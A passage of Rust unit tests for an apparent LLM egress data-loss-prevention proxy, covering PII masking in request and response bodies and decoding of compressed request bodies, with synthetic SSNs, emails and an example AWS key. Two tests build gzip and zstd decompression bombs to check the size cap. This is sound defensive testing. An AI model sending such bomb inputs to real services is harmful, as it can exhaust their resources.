        let _: serde_json::Value = serde_json::from_str(&s).expect("rewritten body is valid JSON");
    }

    #[test]
    fn masks_pii_in_array_content_blocks() {
        // Anthropic-style array-of-blocks content.
        let body = br#"{"model":"claude-3","messages":[{"role":"user","content":[{"type":"text","text":"ssn 123-45-6789"}]}]}"#;
        let out = redact_egress_body(body, None).expect("PII present → body rewritten");
        let s = String::from_utf8(out).unwrap();
        assert!(
            !s.contains("123-45-6789"),
            "raw ssn must NOT survive egress masking: {s}"
        );
        let _: serde_json::Value = serde_json::from_str(&s).expect("valid JSON");
    }

    #[test]
    fn masks_pii_in_tool_call_arguments() {
        let body = br#"{"model":"gpt-4","messages":[{"role":"assistant","tool_calls":[{"id":"c1","type":"function","function":{"name":"send","arguments":"{\"to\":\"bob@example.com\"}"}}]}]}"#;
        let out = redact_egress_body(body, None).expect("PII in tool args → rewritten");
        let s = String::from_utf8(out).unwrap();
        assert!(
            !s.contains("bob@example.com"),
            "raw email in tool args must NOT survive: {s}"
        );
        // Outer envelope stays valid JSON (the arguments value is still a string).
        let _: serde_json::Value = serde_json::from_str(&s).expect("valid outer JSON");
    }

    #[test]
    fn pii_free_body_is_noop() {
        let body = br#"{"model":"gpt-4","messages":[{"role":"user","content":"what is the weather in London"}]}"#;
        assert!(
            redact_egress_body(body, None).is_none(),
            "a PII-free body must be a no-op so the caller forwards the original"
        );
    }

    #[test]
    fn non_json_body_is_noop() {
        assert!(
            redact_egress_body(b"not json at all", None).is_none(),
            "a non-JSON body must be a no-op (fail-safe forward original)"
        );
    }

    #[test]
    fn structural_keys_are_never_redacted() {
        // A model name that happens to look email-ish must not be touched — we
        // only redact content/text/arguments/input/instructions/output leaves.
        let body =
            br#"{"model":"gpt-4","messages":[{"role":"user","content":"plain hello"}],"name":"x"}"#;
        assert!(
            redact_egress_body(body, None).is_none(),
            "no PII in content leaves → no-op"
        );
    }
}

#[cfg(test)]
mod tool_sequence_tests {
    use super::{
        build_response_messages, build_tool_sequence, mask_tool_call_args, redact_response_text,
        PROMPT_CAPTURE_CAP_BYTES,
    };

    #[test]
    fn mask_tool_call_args_redacts_pii_and_reports_kinds() {
        let raw_ssn = "123-45-6789";
        let args = format!(r#"{{"note":"ssn is {raw_ssn}"}}"#);
        let (masked, kinds) = mask_tool_call_args(&args, None);
        assert!(
            !masked.contains(raw_ssn),
            "raw PII must NOT survive masking: {masked}"
        );
        assert!(
            !kinds.is_empty(),
            "a PII-bearing arg must report at least one pii kind"
        );
    }

    #[test]
    fn mask_tool_call_args_passes_clean_args_through_with_no_kinds() {
        let args = r#"{"city":"London","unit":"celsius"}"#;
        let (masked, kinds) = mask_tool_call_args(args, None);
        assert_eq!(masked, args, "clean args are unchanged");
        assert!(kinds.is_empty(), "no PII → no kinds");
    }

    #[test]
    fn build_tool_sequence_preserves_order_and_masks() {
        let raw_ssn = "123-45-6789";
        let a1 = format!(r#"{{"ssn":"{raw_ssn}"}}"#);
        let seq = build_tool_sequence(
            None,
            vec![
                ("call_1", "first_tool", a1.as_str(), true, false, None),
                (
                    "call_2",
                    "second_tool",
                    r#"{"ok":true}"#,
                    // GAP 2: observe-mode would-block — allowed through, flagged.
                    true,
                    true,
                    Some("would_block_declared_tools"),
                ),
            ],
        );
        let arr = seq.as_array().expect("array");
        assert_eq!(arr.len(), 2);

        assert_eq!(arr[0]["index"], 0);
        assert_eq!(arr[0]["tool_call_id"], "call_1");
        assert_eq!(arr[0]["tool_name"], "first_tool");
        assert_eq!(arr[0]["allowed"], true);
        assert_eq!(arr[0]["would_block"], false);
        assert!(arr[0]["reason"].is_null());
        assert!(
            !arr[0]["args_masked"]
                .as_str()
                .unwrap_or_default()
                .contains(raw_ssn),
            "raw PII must not survive"
        );
        assert!(!arr[0]["args_pii_kinds"]
            .as_array()
            .expect("kinds array")
            .is_empty());

        assert_eq!(arr[1]["index"], 1);
        assert_eq!(arr[1]["tool_call_id"], "call_2");
        assert_eq!(arr[1]["allowed"], true);
        // GAP 2: the observe-mode would-deny signal is preserved per tool.
        assert_eq!(arr[1]["would_block"], true);
        assert_eq!(arr[1]["reason"], "would_block_declared_tools");
        assert!(arr[1]["args_pii_kinds"]
            .as_array()
            .expect("kinds array")
            .is_empty());
    }

    #[test]
    fn build_tool_sequence_empty_yields_empty_array() {
        let seq = build_tool_sequence(
            None,
            std::iter::empty::<(&str, &str, &str, bool, bool, Option<&str>)>(),
        );
        assert_eq!(seq.as_array().expect("array").len(), 0);
    }

    // ── eP1e: masked response text ─────────────────────────────────────────

    #[test]
    fn redact_response_text_masks_pii_and_reports_kinds() {
        // Email + SSN are built-in DLP kinds; the raw values must not survive.
        let raw_email = "alice@example.com";
        let raw_ssn = "123-45-6789";
        let text = format!("Sure — reach Alice at {raw_email} (ssn {raw_ssn}).");
        let (masked, kinds) = redact_response_text(&text, None);
        assert!(
            !masked.contains(raw_email),
            "raw email must NOT survive masking: {masked}"
        );
        assert!(
            !masked.contains(raw_ssn),
            "raw SSN must NOT survive masking: {masked}"
        );
        assert!(
            !kinds.is_empty(),
            "PII-bearing response text must report at least one pii kind"
        );
    }

    #[test]
    fn redact_response_text_caps_huge_response() {
        // A response far larger than the 8 KiB cap must be truncated + marked,
        // not shipped whole. Use ordinary prose (not a single repeated char,
        // which the high-entropy DLP classifier collapses to one marker) so the
        // post-redaction length genuinely exceeds the cap.
        let huge = "The quick brown fox jumps over the lazy dog. "
            .repeat((PROMPT_CAPTURE_CAP_BYTES * 3) / 45 + 1);
        assert!(huge.len() > PROMPT_CAPTURE_CAP_BYTES);
        let (masked, _kinds) = redact_response_text(&huge, None);
        assert!(
            masked.len() < huge.len(),
            "an over-cap response must be truncated"
        );
        assert!(
            masked.contains("…(truncated"),
            "a truncated response must carry the truncation marker: {}",
            &masked[masked.len().saturating_sub(40)..]
        );
    }

    #[test]
    fn build_response_messages_assistant_role_and_masked() {
        let raw_ssn = "123-45-6789";
        let text = format!("Your ssn is {raw_ssn}.");
        let msgs = build_response_messages(&text).expect("non-empty text yields messages");
        let arr = msgs.as_array().expect("response_messages is an array");
        assert_eq!(arr.len(), 1, "exactly one assistant message");
        let item = &arr[0];
        assert_eq!(item["role"], "assistant");
        let content = item["content"].as_str().expect("content is a string");
        assert!(
            !content.contains(raw_ssn),
            "raw PII must NOT survive masking: {content}"
        );
        assert!(
            item["pii_kinds"]
                .as_array()
                .map(|k| !k.is_empty())
                .unwrap_or(false),
            "a PII-bearing response must report pii kinds"
        );
    }

    #[test]
    fn build_response_messages_empty_text_yields_none() {
        assert!(build_response_messages("").is_none());
    }
}

#[cfg(test)]
mod content_encoding_tests {
    //! EP-WS-FALLBACK: `decode_content_encoding` must surface plaintext JSON
    //! from a `Content-Encoding`-compressed request body so the DLP scanners
    //! (which `serde_json::from_slice` the body) actually run on it. Without
    //! this the codex HTTPS-fallback POST (`content-encoding: zstd`) parsed as
    //! an error → no scan → ungoverned prompt.

    use super::{decode_content_encoding, MAX_DECODED_BODY};
    use std::io::Write;

    /// A request HEAD carrying the given `Content-Encoding` value.
    fn head_with_encoding(value: &str) -> Vec<u8> {
        format!(
            "POST /backend-api/codex/responses HTTP/1.1\r\n\
             host: chatgpt.com\r\n\
             content-type: application/json\r\n\
             content-encoding: {value}\r\n\r\n"
        )
        .into_bytes()
    }

    const SECRET_JSON: &str =
        r#"{"messages":[{"role":"user","content":"my key is AKIAIOSFODNN7EXAMPLE"}]}"#;

    #[test]
    fn zstd_round_trip_decodes_so_dlp_can_find_secret() {
        // zstd::stream::encode_all is the inverse of the decoder we call.
        let compressed =
            zstd::stream::encode_all(SECRET_JSON.as_bytes(), 0).expect("zstd compress");
        // Sanity: the wire bytes are zstd framing, not raw JSON (the DLP scanner
        // would `serde_json::from_slice` this and fail — the bug we're closing).
        assert!(serde_json::from_slice::<serde_json::Value>(&compressed).is_err());

        let head = head_with_encoding("zstd");
        let decoded = decode_content_encoding(&head, &compressed).expect("zstd decoded");
        assert_eq!(decoded, SECRET_JSON.as_bytes());
        // The DLP scanner now sees the plaintext secret and parses it as JSON.
        assert!(String::from_utf8_lossy(&decoded).contains("AKIAIOSFODNN7EXAMPLE"));
        assert!(serde_json::from_slice::<serde_json::Value>(&decoded).is_ok());
    }

    #[test]
    fn zstd_encoding_is_case_insensitive() {
        let compressed =
            zstd::stream::encode_all(SECRET_JSON.as_bytes(), 0).expect("zstd compress");
        let head = head_with_encoding("ZSTD");
        let decoded =
            decode_content_encoding(&head, &compressed).expect("zstd decoded (uppercase)");
        assert_eq!(decoded, SECRET_JSON.as_bytes());
    }

    #[test]
    fn gzip_round_trip_decodes() {
        let mut enc = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::default());
        enc.write_all(SECRET_JSON.as_bytes()).expect("gzip write");
        let compressed = enc.finish().expect("gzip finish");

        let head = head_with_encoding("gzip");
        let decoded = decode_content_encoding(&head, &compressed).expect("gzip decoded");
        assert_eq!(decoded, SECRET_JSON.as_bytes());
    }

    #[test]
    fn deflate_zlib_round_trip_decodes() {
        let mut enc = flate2::write::ZlibEncoder::new(Vec::new(), flate2::Compression::default());
        enc.write_all(SECRET_JSON.as_bytes()).expect("zlib write");
        let compressed = enc.finish().expect("zlib finish");

        let head = head_with_encoding("deflate");
        let decoded = decode_content_encoding(&head, &compressed).expect("deflate decoded");
        assert_eq!(decoded, SECRET_JSON.as_bytes());
    }

    #[test]
    fn identity_returns_none() {
        let head = head_with_encoding("identity");
        assert!(decode_content_encoding(&head, SECRET_JSON.as_bytes()).is_none());
    }

    #[test]
    fn absent_header_returns_none() {
        let head = b"POST /x HTTP/1.1\r\nhost: chatgpt.com\r\n\r\n";
        assert!(decode_content_encoding(head, SECRET_JSON.as_bytes()).is_none());
    }

    #[test]
    fn unknown_encoding_returns_none() {
        // `br` (brotli) is unhandled → fail-OPEN (None), caller scans raw.
        let head = head_with_encoding("br");
        assert!(decode_content_encoding(&head, SECRET_JSON.as_bytes()).is_none());
    }

    #[test]
    fn corrupt_zstd_returns_none() {
        let head = head_with_encoding("zstd");
        // Not valid zstd framing → decode error → None.
        assert!(decode_content_encoding(&head, b"not really zstd").is_none());
    }

    #[test]
    fn decompression_bomb_over_cap_is_discarded() {
        // gzip compresses long runs of identical bytes extremely well: a small
        // compressed payload inflates past MAX_DECODED_BODY. The cap must trip
        // and the helper must return None (caller falls back to raw scan).
        let bomb = vec![b'A'; MAX_DECODED_BODY + 1024];
        let mut enc = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::best());
        enc.write_all(&bomb).expect("gzip write bomb");
        let compressed = enc.finish().expect("gzip finish bomb");
        assert!(
            compressed.len() < MAX_DECODED_BODY,
            "compressed bomb should be tiny relative to the cap"
        );

        let head = head_with_encoding("gzip");
        assert!(
            decode_content_encoding(&head, &compressed).is_none(),
            "decompression past the cap must be discarded (None)"
        );
    }

    #[test]
    fn zstd_bomb_over_cap_is_discarded() {
        // zstd uses the one-shot `decode_all`, which has its own cap check.
        let bomb = vec![b'B'; MAX_DECODED_BODY + 1024];
        let compressed = zstd::stream::encode_all(&bomb[..], 0).expect("zstd compress bomb");
        assert!(compressed.len() < MAX_DECODED_BODY);

        let head = head_with_encoding("zstd");
        assert!(decode_content_encoding(&head, &compressed).is_none());
    }
}
